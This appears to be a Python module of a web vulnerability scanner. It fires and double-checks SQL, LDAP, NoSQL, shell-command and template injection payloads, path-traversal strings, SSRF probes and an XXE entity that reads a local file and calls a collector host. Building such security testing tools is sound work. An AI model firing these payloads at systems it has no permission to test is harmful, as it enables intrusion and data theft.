"""Attacks on every input point. Each one is confirmed by a second, different request."""

import json
import random
import re
import secrets
import time
from collections import Counter
from html import unescape
from urllib.parse import quote, urljoin

from .client import Session, cookies
from .engine import COLLECTOR, LOGIN, WHO, clone, find_token, norm
from .jsapi import rows
from .surface import FILLED

BUSY = re.compile(r"database(?: table| schema)? is locked|SQLITE_BUSY|too many connections|Lock wait timeout|deadlock|"
                  r"server has gone away|remaining connection slots|connection refused", re.IGNORECASE)


class SqlErrors:
    """Errors about the text of a statement. A database that is only busy says nothing about our quote."""

    def __init__(self, pattern):
        self.pattern = pattern

    def search(self, text):
        for m in self.pattern.finditer(text):
            if not BUSY.search(text[max(0, m.start() - 200):m.end() + 200]):
                return m
        return None


SQL_ERRORS = SqlErrors(re.compile(
    r"SQL syntax.{0,60}(?:MySQL|MariaDB)|mysqli?_(?:\w{3,30}\(|sql_exception)|MySqlException|PostgreSQL.{0,20}ERROR|pg_query|PSQLException|"
    r"psycopg2?\.|unterminated quoted string at or near|syntax error at or near|SQLite3?::|sqlite3\.\w*Error|"
    r"SQLITE_ERROR|unrecognized token|SQLSTATE\[|ODBC SQL Server|Unclosed quotation mark|ORA-\d{5}|"
    r"JdbcSQL\w*Exception|BadSqlGrammar|SQLSyntaxErrorException|near \".{1,20}\": syntax error|"
    r"Syntax error: Encountered \"|Syntax error in SQL statement|DB2 SQL error|SQLCODE=-\d|"
    r"SequelizeDatabaseError|sqlalchemy\.exc\.|PrismaClient\w*Error.{0,200}syntax", re.IGNORECASE | re.DOTALL))
REDIRECT_NAMES = re.compile(r"url|redirect|next|return|dest|goto|continue|callback|to$|target", re.IGNORECASE)
LDAP_ERRORS = re.compile(r"javax\.naming\.|LDAPException|LdapErr|Bad search filter|as an LDAP filter|"
                         r"Invalid DN syntax|supplied argument is not a valid ldap|ldap_search\(\)|"
                         r"Unbalanced parenthes[ei]s.{0,40}filter|InvalidFilterError", re.IGNORECASE)
FILE_NAMES = re.compile(r"file|path|doc|page|template|name|load|read|include|folder|resource", re.IGNORECASE)
# settings that sit near the program itself, for apps that only look inside their own folder
KNOWN_FILES = {
    "application.properties": r"(?m)(server\.port|spring\.[\w.-]+)\s*=", "application.yml": r"(?m)^\s*(spring|server):",
    "WEB-INF/web.xml": r"<web-app", "package.json": r'"(dependencies|scripts)"\s*:|\\"dependencies\\"\s*:',
    "requirements.txt": r"(?m)^[\w-]+==\d", "composer.json": r'\\?"require\\?"\s*:'}
MARKUP = "<rpx>"  # no quotes: they could break a query and hide the echo


def cut(text, needle, width=300):
    i = text.find(needle)
    if i < 0:
        return text[:width]
    return text[max(0, i - width // 2):i + width]


def hide(text):
    """Settings files hold secrets: show the names, not the values."""
    return re.sub(r"((?:pass|secret|key|token)[\w.-]*\s*[=:]\s*)[^\s,]+", r"\1…", text, flags=re.IGNORECASE)


def shown(r):
    return f"HTTP {r.status}\n{r.text[:800]}"


def is_login(r):
    return r.method == "POST" and r.body and LOGIN.search(r.path) \
        and any("pass" in k.lower() for k in r.body)


def base_ok(scan, r):
    """Worth attacking: it answers."""
    return scan.baseline(r).status not in (0, 405)


def sqli_error(scan, r, p):
    if not base_ok(scan, r):
        return
    where, me = scan.where(r, p), scan.me()
    v = str(r.value(p))
    scan.reach("sqli-error", r, where)
    if r.writes and r.body and COLUMN_NAMES.search(p[1]):  # what an earlier request has made is not made again, and the column never used
        r = clone(r, {k: f"rp{secrets.token_hex(3)}" if x == FILLED and k != p[1] else x for k, x in r.body.items()})
    clean = r.send(scan.client, me, p, v)
    if SQL_ERRORS.search(clean.text):  # the page shows such text anyway
        sqli_column(scan, r, p, clean)
        return
    odd = "rp" + secrets.token_hex(3) + "'q"
    a = r.send(scan.client, me, p, odd)
    told = re.search(r"\b(select|insert|update|delete)\b[^<]{0,300}?\b(from|into|set)\b[^<]{0,400}?'%?" + odd + "%?'",
                     unescape(a.text), re.IGNORECASE)
    if told:  # with a second quote or a backslash before it, it would be harmless
        scan.found("sqli-error", where, f"화면에 나온 SQL 문장에서 입력값 `{odd}`의 따옴표가 처리되지 않아 문자열이 거기서 끝났습니다.",
                   r.show(p, odd, session=me), told.group(0)[-400:])
        return
    for q in ("'", '"', "\\'"):
        a = r.send(scan.client, me, p, v + q)
        m = SQL_ERRORS.search(a.text)
        no = NO_COLUMN.search(a.text) if m else None
        named = a.text[no.start():no.end() + 80] if no else ""  # the name of that column is what another field says
        if others := [x for x in r.points() if x != p and str(r.value(x)) and str(r.value(x)) in named]:
            for other in others:
                sqli_column(scan, clone(r, {**r.body, p[1]: v + q}) if p[0] == "body" else r, other, a)
            return
        # an even number of quotes is a correct SQL string again
        if m and not SQL_ERRORS.search(r.send(scan.client, me, p, v + "''" if q == "'" else v).text):
            scan.found("sqli-error", where,
                       f"값 끝에 `{q}`를 붙이면 데이터베이스 오류 \"{m.group(0)[:80]}\"가 나오고, "
                       "올바른 값으로는 나오지 않았습니다.",
                       r.show(p, v + q, session=me), cut(a.text, m.group(0)))
            return
    sqli_error_after(scan, r, p)


COLUMN_NAMES = re.compile(r"(?i)column|field|sort|order|attribute")
NO_COLUMN = re.compile(r"(?i)no such column|no column named|unknown column|column [^<]{1,80} does not exist|invalid column name")
BAD_SQL = re.compile(r"(?i)syntax error|error in your SQL syntax|unrecognized token|unterminated|unclosed quotation")


def sqli_column(scan, r, p, clean):
    """The value is the name of a column, so even a plain word is a database error. Kept inside its quotes, any other
    word is just another column that does not exist. One that leaves them breaks the statement."""
    where, me, v = scan.where(r, p), scan.me(), "rp" + secrets.token_hex(3)
    if not NO_COLUMN.search(clean.text) or v not in (plain := r.send(scan.client, me, p, v).text) or not NO_COLUMN.search(plain):
        return
    for q in ('"', "`", "'", "]", " z"):
        a = r.send(scan.client, me, p, f"{v}{q} z")
        m = BAD_SQL.search(unescape(a.text))
        if m and SQL_ERRORS.search(a.text) and not NO_COLUMN.search(a.text):
            scan.found("sqli-error", where, f"값 `{v}`은 없는 열의 이름이라고 답하지만, `{v}{q} z`를 보내면 SQL 문장이 깨져 "
                       f"\"{m.group(0)}\" 오류가 나왔습니다. 값이 열 이름 자리에 그대로 들어갑니다.",
                       r.show(p, f"{v}{q} z", session=me), cut(unescape(a.text), m.group(0)))
            return


def next_page(scan, r, session, value, p):
    """The page a refused form sends us back to, as a new visitor would see it: errors are often shown there."""
    a = r.send(scan.client, session, p, value)
    to = urljoin(scan.client.base + r.path, a.header("location"))
    if a.status not in range(300, 400) or not to.startswith(scan.client.base + "/"):
        return ""
    s = (session or Session()).but(cookies(a))
    return scan.client.send("GET", to[len(scan.client.base):], s).text


def sqli_error_after(scan, r, p):
    """The database error is on the page that follows."""
    if r.kind not in ("form", "multipart") or scan.baseline(r).status not in range(300, 400):
        return
    where, v = scan.where(r, p), str(r.value(p))
    me = None if is_login(r) else scan.me()
    m = None
    for value, bad in ((v + "'", True), (v + "''", False)) * 2:  # in turns: a message may come from another request
        text = next_page(scan, r, me, value, p)
        seen = SQL_ERRORS.search(text)
        if bool(seen) != bad:
            return
        if seen:
            m, page = seen, text
    scan.found("sqli-error", where, f"값 끝에 `'`를 붙이면 이어지는 화면에 데이터베이스 오류 \"{m.group(0)[:80]}\"가 나오고, "
               "따옴표를 두 개 붙이면 나오지 않았습니다. 두 번 되풀이해도 같았습니다.",
               r.show(p, v + "'", session=me), cut(page, m.group(0)))


def ldap(scan, r, p):
    if not base_ok(scan, r):
        return
    where, me, v = scan.where(r, p), scan.me(), str(r.value(p))
    scan.reach("ldap", r, where)
    if LDAP_ERRORS.search(r.send(scan.client, me, p, v).text):
        return
    for bad in (v + ")(", v + "("):
        a = r.send(scan.client, me, p, bad)
        m = LDAP_ERRORS.search(a.text)
        if m and not LDAP_ERRORS.search(r.send(scan.client, me, p, v + "rp").text):
            scan.found("ldap", where, f"`{bad}`를 넣으면 디렉터리 조회식 오류 \"{m.group(0)[:60]}\"가 나오고, "
                       "괄호가 없는 값으로는 나오지 않았습니다.", r.show(p, bad, session=me), cut(a.text, m.group(0)))
            return

    def ask(name):
        # a directory ignores upper and lower case; an account that an earlier attack signed up
        # under the very same text does not match
        name = "".join(random.choice((c.lower(), c.upper())) for c in name)
        value = f"*)({name}=*"
        a = r.send(scan.client, me, p, value)
        return (a.status, norm(a.text, value, v)), a, value

    if ask("objectClass")[0] == ask("rpnonesuch")[0]:
        return
    # the same words without the brackets mean nothing to a directory
    if len({norm(r.send(scan.client, me, p, x).text, x, v) for x in ("*] [objectClass=*", "*] [rpnone=*")}) > 1:
        return
    yes, no = [], []
    for i in range(3):  # in turns, so that a target that changes by itself does not look like an answer
        yes.append(ask("objectClass"))
        no.append(ask(f"rpnonesuch{i}"))
    plain = r.send(scan.client, me, p, "rpnone")
    if len({x[0] for x in yes}) == 1 and len({x[0] for x in no}) == 1 and yes[0][1].ok and yes[0][0] != no[0][0] \
            and norm(plain.text, "rpnone", v) != yes[0][0][1]:
        scan.found("ldap", where, f"항상 참인 조회 조건 `{yes[0][2]}`과 거짓인 조건 `{no[0][2]}`의 결과가 "
                   "번갈아 세 번 보내도 똑같이 갈렸습니다.", r.show(p, yes[0][2], session=me), shown(yes[0][1]))


def boolean_pairs(v, either=True):
    """EITHER: also with OR, which could make an update reach every record."""
    n = random.randint(1000, 9999)
    if re.fullmatch(r"-?\d+", v):
        yield f"{v} AND {n}={n}", f"{v} AND {n}={n + 1}"
    for tail in ("", ")", "))"):
        yield f"{v}'{tail} AND {n}={n}-- ", f"{v}'{tail} AND {n}={n + 1}-- "
        yield f"{v}%'{tail} AND {n}={n}-- ", f"{v}%'{tail} AND {n}={n + 1}-- "
    yield f"%' AND {n}={n}-- ", f"%' AND {n}={n + 1}-- "  # a search box: everything, or nothing
    if not either:
        return
    # our value may match nothing, and then no AND can show a difference
    yield f"{v}' OR {n}={n}-- ", f"{v}' OR {n}={n + 1}-- "
    yield f"{v}') OR {n}={n}-- ", f"{v}') OR {n}={n + 1}-- "


def sums(yes):
    """The same two conditions, but only a database that calculates can tell them apart. A page that packs or hashes what
    it is sent also answers 5=5 and 5=6 differently."""
    n = int(re.search(r"(\d+)=\d+(?=-- $|$)", yes).group(1))
    return tuple(re.sub(r"\d+=\d+(?=-- $|$)", f"{n}={n + 7}-{less}", yes) for less in (7, 8))


def steady(ask, pairs, times=4):
    """Does ASK still give the same for every (question, answer)? In a random order, so that a page that changes for its own reasons cannot follow by luck."""
    turns = list(pairs) * times
    random.shuffle(turns)
    return all(ask(x) == want for x, want in turns)


def sqli_any(scan, r, p):
    """OR on requests that write, last of all: in an update it could change every record of the copy."""
    if not any(scan.has(c, scan.where(r, p)) for c in ("sqli-error", "sqli-boolean", "sqli-time")):
        sqli_boolean(scan, r, p, either=True)


def widen(scan):
    scan.pool(sqli_any, [(r, p) for r, p in scan.points() if r.writes])


def sqli_boolean(scan, r, p, either=False):
    base = scan.baseline(r)
    if base.status == 0:
        return
    where, me, v = scan.where(r, p), scan.me(), str(r.value(p))
    if v in (FILLED, "rp@example.com") and WHO.search(p[1]):
        v = next(iter(scan.own(p[1])), v)  # with nobody's name AND shows nothing: use one that exists
    scan.reach("sqli-boolean", r, where)

    def ask(value):
        a = r.send(scan.client, me, p, value)
        return a.status, norm(a.text, value, v)

    def again():
        with scan.lock:
            scan.unsure.append((r, p))

    if ask(v) != ask(v):  # the answer changes by itself, or because of what we send next to it
        return again()
    for i, _ in enumerate(list(boolean_pairs(v, either or not r.writes))):
        proof, first = None, None
        for _round in range(3):
            yes, no = list(boolean_pairs(v, either or not r.writes))[i]
            a, b = ask(yes), ask(no)
            if 0 in (a[0], b[0]):  # silence proves nothing: ask once more when it is quiet
                return again()
            # true must always look the same, false must always look the same, and they differ
            if a == b or a[0] >= 400 or first not in (None, (a, b)):
                break
            proof, first = (yes, no), (a, b)
        else:
            # any odd value may also change the answer; a third shape must not look "true"
            if ask(proof[0].replace("AND", "ANDX").replace(" OR ", " ORX ")) != first[0] and steady(
                    ask, zip(proof, first, strict=True)) and steady(ask, zip(sums(proof[0]), first, strict=True), 2):
                a = r.send(scan.client, me, p, proof[1])
                scan.found("sqli-boolean", where,
                           f"참인 조건 `{proof[0]}`과 거짓인 조건 `{proof[1]}`의 결과가 서로 "
                           "달랐습니다. 숫자를 바꿔 세 번 되풀이해도 똑같이 갈렸습니다.",
                           r.show(p, proof[1], session=me), shown(a))
                return


SLEEPS = [("{v}' AND SLEEP({s})-- ", 1), ("{v}' OR (SELECT 1 FROM (SELECT SLEEP({s}))x)-- ", 1),
          ("{v} AND SLEEP({s})", 1),
          # in the middle of a value that is being saved, the rest of the statement must stay as it is
          ("{v}'+(SELECT 1 FROM (SELECT SLEEP({s}))x)+'", 1),
          ("{v}'||(SELECT pg_sleep({s}))||'", 1), ("{v};SELECT pg_sleep({s})-- ", 1),
          ("{v}';SELECT pg_sleep({s})-- ", 1), ("{v}';WAITFOR DELAY '0:0:{s}'-- ", 1)]
SHELL_SLEEPS = [("{v};sleep {s}", 1), ("{v}|sleep {s}", 1), ("{v}\nsleep {s}\n", 1),
                ("{v}$(sleep {s})", 1), ("{v}';sleep {s};'", 1), ('{v}";sleep {s};"', 1)]


def timed(scan, r, p, check, shapes, what):
    if not base_ok(scan, r):
        return
    where, me, v = scan.where(r, p), scan.me(), str(r.value(p))
    scan.reach(check, r, where)
    if any(scan.has(c, where) for c in ("sqli-error", "sqli-boolean", "cmdi", "ssti")):
        return  # proved without waiting
    silent = 0
    for shape, _ in shapes:
        value = shape.format(v=v, s=3)
        a = r.send(scan.client, me, p, value)
        if a.status == 0:  # it never answers an odd value: no delay can be measured here
            silent += 1
            if silent > 1:
                return
            continue
        if a.seconds < 2.8:
            continue
        with scan.lock:
            scan.slow.append((r, p, check, shape, what))


def verify_timed(scan):
    """Measure alone, after everything else: a busy target is slow for other reasons."""
    waits = (0, 4, 0, 2, 0, 3)
    first = {(id(x[0]), x[1], x[2]): i for i, x in reversed(list(enumerate(scan.slow)))}
    # one try for every input before a second one for any
    for _, (r, p, check, shape, what) in sorted(
            enumerate(scan.slow), key=lambda x: first[id(x[1][0]), x[1][1], x[1][2]] != x[0]):
        if scan.has(check, scan.where(r, p)):
            continue
        if time.time() > scan.until:  # what comes after needs its time too
            scan.cut += 1
            continue
        me, v = scan.me(), str(r.value(p))
        times = []
        for s in waits:
            times.append(r.send(scan.client, me, p, shape.format(v=v, s=s)).seconds)
            if not s - 0.2 < times[-1] < s + (0.9 if s else 1.5):
                break
        else:
            scan.found(check, scan.where(r, p), f"{what} 대기 시간을 0초, 4초, 0초, 2초, 0초, 3초로 바꾸면 응답도 "
                       + ", ".join(f"{t:.1f}초" for t in times) + "로 따라 바뀌었습니다.",
                       r.show(p, shape.format(v=v, s=3), session=me))
    scan.slow = []


def sqli_time(scan, r, p):
    timed(scan, r, p, "sqli-time", SLEEPS, "데이터베이스")


def sqli_login(scan, r):
    if not is_login(r):
        return
    where = scan.where(r)
    names = [k for k in r.body if "pass" not in k.lower() and isinstance(r.body[k], str)]
    wrong = {k: "rp-no-such-user" for k in names}
    miss = r.send(scan.client, body=wrong)
    if miss.status == 0:
        return
    scan.mark("sqli-login", where)
    if find_token(miss.json()):
        return
    for k in names:
        for inj in ("' OR 1=1-- ", "' OR '1'='1", "') OR 1=1-- ", '" OR 1=1-- '):
            body = {**wrong, k: "rp-no-such-user" + inj}
            a = r.send(scan.client, body=body)
            # a visitor often gets a cookie anyway: then it takes another page, which a false condition does not open
            cookie = a.all("set-cookie") and a.status in (302, 303) and (not miss.all("set-cookie") or (
                a.header("location") != miss.header("location") and r.send(scan.client, body={
                    **wrong, k: "rp-no-such-user" + inj.replace("OR", "AND").replace("1=1", "1=2").replace("'1'='1", "'1'='2")
                }).header("location") == miss.header("location")))
            if a.status < 400 and (find_token(a.json()) or cookie):
                scan.found("sqli-login", where,
                           f"없는 계정으로는 로그인되지 않지만 `{k}`에 `{body[k]}`를 넣으면 "
                           "로그인됐습니다.", r.show(body=body), shown(a))
                return


def with_operator(scan, r, p, op):
    """Send R with an operator, like {"$ne": "x"}, where the value of P was."""
    me = scan.me()
    if p[0] == "body":
        if r.kind == "json":
            return r.send(scan.client, me, body={p[1]: op})
        q = clone(r, {k: v for k, v in r.body.items() if k != p[1]})
        (k, v), = op.items()
        return q.send(scan.client, me, body={f"{p[1]}[{k}]": v})
    q = clone(r, r.body or {})
    q.body = r.body
    q.query.pop(p[1], None)
    (k, v), = op.items()
    q.query[f"{p[1]}[{k}]"] = v
    return q.send(scan.client, me)


def nosqli(scan, r, p):
    if not base_ok(scan, r) or p[0] == "path":
        return
    where, me = scan.where(r, p), scan.me()
    scan.reach("nosqli", r, where)

    def ask(op):
        return with_operator(scan, r, p, op)

    none = r.send(scan.client, me, p, "rpnone7391")
    real = str(r.value(p))
    yes, no = ask({"$ne": "rpnone7391"}), ask({"$in": "rpnone7391"})
    if not yes.ok or none.text == yes.text or yes.status == no.status and yes.text == no.text:
        return
    if none.ok and len(yes.body) <= len(none.body):
        return
    odd = ask({"$rpx": "rpnone7391"})  # an unknown operator must not behave the same
    if odd.ok:
        return
    if not ask({"$ne": "rpnone7392"}).ok or r.send(scan.client, me, p, "rpnone7392").text != none.text:
        return
    scan.found("nosqli", where,
               f"없는 값으로는 결과가 없지만 `{{\"$ne\": …}}` 연산자를 넣으면 결과가 나왔습니다. "
               f"원래 값은 `{real[:40]}`입니다.",
               r.show(p, json.dumps({"$ne": "rpnone7391"}), session=me), shown(yes))


ASKS = re.compile(r"^(query|expr\w*|formula|promql|jql|filter_?expr\w*)$", re.IGNORECASE)  # a language of its own, by design


def computed(scan, r, p):
    """Shell output, templates and eval: only a computed result counts, never an echo."""
    base = scan.baseline(r)
    if base.status == 0:
        return
    where, me, v = scan.where(r, p), scan.me(), str(r.value(p))

    def try_all(check, shapes, wrap, proof):
        scan.reach(check, r, where)
        for shape in shapes:
            wins = 0
            for _ in range(2):  # twice with new numbers
                a, b = random.randint(30000, 90000), random.randint(30000, 90000)
                value = shape.replace("V", v, 1).replace("AAA", str(a)).replace("BBB", str(b))
                want = wrap.format(a * b)
                got = r.send(scan.client, me, p, value)
                if want not in got.text and want not in str(got.headers):
                    break
                wins += 1
            if wins == 2 and check == "ssti":
                # a database also calculates, and only a database ignores the case of a name
                a, b = random.randint(30000, 90000), random.randint(30000, 90000)
                value2 = shape.replace("AAA*BBB", f"aBs(-{a})*{b}")
                if any((c, where) in scan.findings for c in ("sqli-error", "sqli-boolean")):
                    return
                if str(a * b) in r.send(scan.client, me, p, value2).text:
                    scan.found("sqli-boolean", where, f"`{value2}`를 넣자 데이터베이스가 계산한 결과 "
                               f"`{a * b}`가 응답에 나왔습니다.", r.show(p, value2, session=me))
                    return
            if wins == 2 and check == "ssti" and shape == "AAA*BBB" and got.json() is not None and ASKS.search(p[1]):
                scan.found(check, where, f"`{value}`를 넣자 계산 결과 `{want}`가 응답에 나왔습니다. 질의나 계산식을 받는 기능이라면 원래 하는 "
                           "일이고, 코드까지 실행되는지는 따로 확인합니다.", r.show(p, value, session=me), cut(got.text, want), "low",
                           title="계산식을 그대로 계산하는 입력")
                return
            if wins == 2:
                scan.found(check, where, proof.format(value=value, want=want),
                           r.show(p, value, session=me), cut(got.text, want))
                return

    try_all("cmdi", ["V;echo rp$((AAA*BBB))x", "V|echo rp$((AAA*BBB))x", "V\necho rp$((AAA*BBB))x\n",
                     "$(echo rp$((AAA*BBB))x)", "V';echo rp$((AAA*BBB))x;'",
                     'V";echo rp$((AAA*BBB))x;"'], "rp{}x",
            "`{value}`를 넣자 서버의 셸이 계산한 `{want}`가 응답에 나왔습니다.")
    try_all("ssti", ["{{AAA*BBB}}", "${AAA*BBB}", "<%= AAA*BBB %>", "#{AAA*BBB}", "{AAA*BBB}",
                     "AAA*BBB", "'+str(AAA*BBB)+'", "'+(AAA*BBB)+'"], "{}",
            "`{value}`를 넣자 계산 결과 `{want}`가 응답에 나왔습니다.")


def cmdi_time(scan, r, p):
    timed(scan, r, p, "cmdi", SHELL_SLEEPS, "셸 명령의")


def path_traversal(scan, r, p):
    if not base_ok(scan, r):
        return
    where, me = scan.where(r, p), scan.me()
    scan.reach("path-traversal", r, where)
    target = scan.canary["text_path"]
    up = "../" * 9 + target.lstrip("/")
    v = str(r.value(p))
    shapes = [target, up, up.replace("../", "....//"), up.replace("../", "..%2f"),
              "file://" + target, v.rsplit("/", 1)[0] + "/" + up if "/" in v else "./" + up]
    if "." in v:
        shapes.append(up + "\0." + v.rsplit(".", 1)[1])
    for value in shapes:
        for raw in ((False, True) if p[0] == "path" else (False,)):
            if raw and re.search(r"[\s\0]", value):
                continue
            a = r.send(scan.client, me, p, value, raw=raw)
            if scan.canary["secret"] in a.text:
                scan.found("path-traversal", where,
                           f"`{value}`를 넣자 앱 폴더 밖에 둔 시험용 파일의 내용이 응답에 나왔습니다.",
                           r.show(p, value, session=me), cut(a.text, scan.canary["secret"]))
                return
    if allowed_page(scan, r, p, where, up) or folder_listed(scan, r, p, where):
        return
    if not (FILE_NAMES.search(p[1]) or re.search(r"\.\w{2,4}$", v)):
        return
    normal = scan.baseline(r).text
    for name, looks in KNOWN_FILES.items():
        if re.search(looks, normal):
            continue
        for up in range(1, 6):
            value = "../" * up + name
            a = r.send(scan.client, me, p, value)
            m = re.search(looks, a.text) if a.ok else None
            if m:
                scan.found("path-traversal", where, f"`{value}`를 넣자 정해진 폴더 밖에 있는 앱의 설정 파일 "
                           "내용이 응답에 나왔습니다.", r.show(p, value, session=me), hide(cut(a.text, m.group(0))))
                return


CHOSEN = re.compile(r"target|goto|page|include|module|view|tpl|template|action|load|script", re.IGNORECASE)


def allowed_page(scan, r, p, where, up):
    """Only pages of its own are taken, but the check stops at the question mark: page.php?/../../file"""
    if r.key not in scan.hot or not CHOSEN.search(p[1]) or p[0] == "path":
        return False
    pages = dict.fromkeys(x.path.rsplit("/", 1)[-1] for x in scan.surface.reqs.values() if x.path.endswith(".php"))
    normal, texts = scan.baseline(r).text, {}
    for name in ("README", "README.md", "LICENSE", "composer.json", "robots.txt"):  # it may be kept inside its own folder
        a = scan.client.send("GET", f"/{name}", scan.me())
        line = next((x.strip() for x in a.text.splitlines() if len(x.strip()) > 12 and not re.search(r"[<>&\"']", x)), "")
        if a.ok and "html" not in a.kind and line and line not in normal:
            texts[name] = line
    for page in list(pages)[:60]:
        for name, line in list(texts.items())[:2]:
            value = f"{page}%3f/../{name}"
            if line in r.send(scan.client, scan.me(), p, value).text:
                scan.found("path-traversal", where, f"허용된 화면 이름 `{page}` 뒤에 `%3f/../`를 이어 붙이자 이름 검사를 지나서, 화면이 아닌 파일 "
                           f"`{name}`의 내용이 화면에 나왔습니다.", r.show(p, value, session=scan.me()), line)
                return True
        for mark in ("?", "%3f"):
            a = r.send(scan.client, scan.me(), p, f"{page}{mark}/{up}")
            if scan.canary["secret"] in a.text:
                scan.found("path-traversal", where, f"허용된 화면 이름 `{page}` 뒤에 `{mark}/../`를 이어 붙이자 이름 검사를 지나서, 앱 폴더 밖에 둔 "
                           "시험용 파일의 내용이 응답에 나왔습니다.", r.show(p, f"{page}{mark}/{up}", session=scan.me()),
                           cut(a.text, scan.canary["secret"]))
                return True
    return False


def folder_listed(scan, r, p, where):
    """The value names a folder, and the page prints what is in it."""
    home, _, name = scan.canary["text_path"].rpartition("/")
    # a page that lists what others are asking for shows our other attacks, with the folder before the name
    alone = re.compile(rf"(?<!{re.escape(home.rsplit('/', 1)[-1])}/){re.escape(name)}")
    lists = lambda text: alone.search(re.sub(r"%(25)*2f|\\\\*/", "/", text, flags=re.IGNORECASE))
    for value in (home, "../" * 9 + home.lstrip("/")):
        a = r.send(scan.client, scan.me(), p, value)
        # we sent the folder, not the name; but the page may show what an earlier attack left there
        if lists(a.text) and not lists(r.send(scan.client, scan.me(), p, value + "-none").text):
            scan.found("path-traversal", where, f"`{value}`를 넣자 앱 폴더 밖에 있는 폴더의 파일 이름 `{name}`이 응답에 "
                       "나왔습니다.", r.show(p, value, session=scan.me()), cut(a.text, name))
            return True
    return False


# where programs hand out files, whether or not a page links there
HOLDERS = ("/download", "/downloads", "/file", "/files", "/upload", "/uploads", "/static", "/assets", "/media",
           "/attachments", "/export", "/backup", "/image", "/images", "/img", "/photo", "/photos", "/thumb", "/thumbnail",
           "/avatar", "/avatars", "/storage", "/data", "/public", "/content", "/doc", "/docs")


def file_folders(files, most=40):
    """The folders of files the answers name. Of many that lie side by side, two are enough."""
    out, beside = [], {}
    for path in sorted(files):
        parts = path.split("/")[1:-1]
        for n in range(1, min(len(parts), 5) + 1):
            here, above = "/" + "/".join(parts[:n]), "/".join(parts[:n - 1])
            if here not in out and beside.get(above, 0) < 2:
                beside[above] = beside.get(above, 0) + 1
                out.append(here)
    return out[:most]


EXTENSIONS = re.compile(r"/(plugins?|themes?|extensions?|modules?|widgets?|add-?ons?|skins?)/?$", re.IGNORECASE)


def extension_folders(scan, tops):
    """Files of plugins and themes are often handed out by a program of their own: /static/plugins/<id>/..."""
    out = []
    for r in list(scan.surface.reqs.values()):
        m = EXTENSIONS.search(r.path)
        if r.method != "GET" or not m or r.path_params:
            continue
        # all of them: the values we fill in for its parameters may filter the list
        found = rows(scan.client.send("GET", r.path, scan.me()).json()) or rows(scan.baseline(r).json())
        names = [str(x[k]) for x in found[:40] if isinstance(x, dict) for k in ("id", "slug", "name") if re.fullmatch(r"[\w.-]{2,60}", str(x.get(k) or ""))]
        out += [f"{top}/{m.group(1)}/{name}" for top in tops for name in names[:3]]
    return out[:40]


def root_traversal(scan, folder):
    """Static file handlers: traversal in the address itself."""
    where = f"GET {folder}/*"
    scan.mark("path-traversal", where)
    target = scan.canary["text_path"].lstrip("/")
    # a program may take one part of the address, and refuse to go higher than the top: so also few steps, all in one part
    whole = target.replace("/", "%2f")
    ways = [up * 9 + target for up in ("../", "..%2f", "%2e%2e/", "%2e%2e%2f", "..%252f", ".%2e/")]
    # empty parts in front: each takes one step up with it, so a check that counts steps sees none too many
    ways += ["%2f" * 7 + "..%2f" * 7 + whole, "/" * 7 + "../" * 7 + target]
    ways += ["..%2f" * n + whole for n in (1, 2, 3, 4, 5, 9)] + ["../" * n + target for n in (1, 2, 3, 4, 5)]
    for way in ways:
        path = f"{folder}/{way}"
        a = scan.client.send("GET", path, scan.me())
        if scan.canary["secret"] in a.text:
            scan.found("path-traversal", where,
                       "주소에 상위 폴더 표기를 넣자 앱 폴더 밖에 둔 시험용 파일의 내용이 나왔습니다.",
                       f"GET {path}", cut(a.text, scan.canary["secret"]))
            return


def ssrf(scan, r, p):
    if scan.baseline(r).status == 405:
        return
    where, me = scan.where(r, p), scan.me()
    scan.reach("ssrf", r, where)
    for shape in ("http://collector:8080/{t}", "//collector:8080/{t}", "http://collector:8080/{t}#.png"):
        t = scan.token("ssrf", where, "넣은 주소로 대상 서버가 요청을 보낸 기록이 수신 서버에 "
                                      "남았습니다.", "")
        value = shape.format(t=t)
        scan.pending[t] = (*scan.pending[t][:3], r.show(p, value, session=me), "")
        r.send(scan.client, me, p, value)


DOCUMENT = re.compile(r"text|content|body|markdown|^md$|html|source|code|template|diagram|uml|script|data|input|svg|css|message|"
                      r"descri|note|report", re.IGNORECASE)
# languages for pages, notes and drawings that fetch what they name
FETCHES = (('HTML', '<img src="URL"><link rel="stylesheet" href="URL"><iframe src="URL"></iframe><svg><image href="URL"/></svg>'),
           ('마크다운', "![x](URL)"), ('그림 언어', "@startuml\n!include URL\n@enduml"), ('CSS', "@import url(URL);"))


def rendered(scan, r, p):
    """A text that the server itself turns into a picture, a PDF or a page: does it fetch the addresses in the text?"""
    if p[0] == "path" or not DOCUMENT.search(p[1]) or r.gql:
        return
    where, me = scan.where(r, p), scan.me()
    scan.reach("ssrf", r, where)
    for kind, shape in FETCHES:
        t = scan.token("ssrf", where, f"{kind} 문법으로 적은 주소를 서버가 직접 불러온 기록이 수신 서버에 남았습니다.", "")
        value = shape.replace("URL", f"{COLLECTOR}/{t}")
        scan.pending[t] = (*scan.pending[t][:3], r.show(p, value, session=me), "")
        a = r.send(scan.client, me, p, value)
        if r.source == "code" and p[0] == "body" and len(r.body) > 1:  # names read in code may belong to different uses
            a = clone(r, {p[1]: value}).send(scan.client, me)
        # often the answer only says where the finished picture is
        for _ in range(2):
            to = urljoin(scan.client.base + r.path, a.header("location")) if a.status in range(300, 400) else ""
            if not to.startswith(scan.client.base + "/"):
                break
            a = scan.client.send("GET", to[len(scan.client.base):], me)
        if "html" in a.kind and a.ok and r.writes:
            for link in dict.fromkeys(re.findall(r"""<(?:img|object|embed|iframe)[^>]+(?:src|data)=["']([^"'#]+)""", a.text)[:4]):
                to = urljoin(scan.client.base + r.path, unescape(link))
                if to.startswith(scan.client.base + "/") and t not in to:
                    scan.client.send("GET", to[len(scan.client.base):], me)


def xxe(scan, r):
    if not r.writes or not base_ok(scan, r):
        return
    where, me = scan.where(r), scan.me()
    if r.wrap:
        _, _, headers, data = r.build()
        r = clone(r, None)
        r.body, r.wrap, r.xml, r.headers = None, "", data.decode(), headers
    if r.xml:  # we know what it normally looks like: keep its shape
        return xxe_known(scan, r, where)
    t = scan.token("xxe", where, "XML이 가리킨 주소로 대상 서버가 요청을 보냈습니다.", "")
    fields = "".join(f"<{k}>&f;</{k}>" for k in (r.body or {}) if re.fullmatch(r"[A-Za-z_]\w*", k))
    xml = (f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY f SYSTEM "file://{scan.canary["text_path"]}">'
           f'<!ENTITY h SYSTEM "{COLLECTOR}/{t}">]><r>{fields or "&f;"}<rp>&h;</rp></r>')
    method, path, _, _ = r.build()
    show = f"{method} {path}\nContent-Type: application/xml\n\n{xml}"
    scan.pending[t] = (*scan.pending[t][:3], show, "")
